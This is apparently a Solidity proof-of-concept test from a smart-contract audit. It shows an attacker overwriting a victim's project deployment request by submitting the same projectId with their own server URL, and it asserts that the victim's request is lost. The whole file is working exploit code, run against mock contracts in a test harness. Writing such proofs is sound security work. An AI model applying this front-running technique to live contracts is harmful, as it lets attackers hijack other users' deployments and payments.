// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L07_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setupNFT(address victim) private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
    }

    function _setupPayment(address attacker) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        _setupNFT(victim);
        _setupPayment(attacker);

        bytes32 pid = keccak256("victim-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://victim.example";
        string memory url2 = "https://attacker.example";

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, prop, workerAddress, url1, 1);
        assertTrue(req1 != bytes32(0), "victim request not created");

        // attacker attempts to clobber the same projectId with a different serverURL
        vm.prank(attacker);
        bytes32 req2 = blueprint.createAgentWithToken(pid, prop, workerAddress, url2, address(mockToken));

        // harmful outcome: attacker's request overwrote victim's project request
        assertTrue(req2 != bytes32(0), "attacker request not created");
        // victim's request should be lost: the project's deployment request ID now points to attacker's
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 1, "unexpected deployment id count");
        assertEq(ids[0], req2, "victim request not clobbered");
    }
}
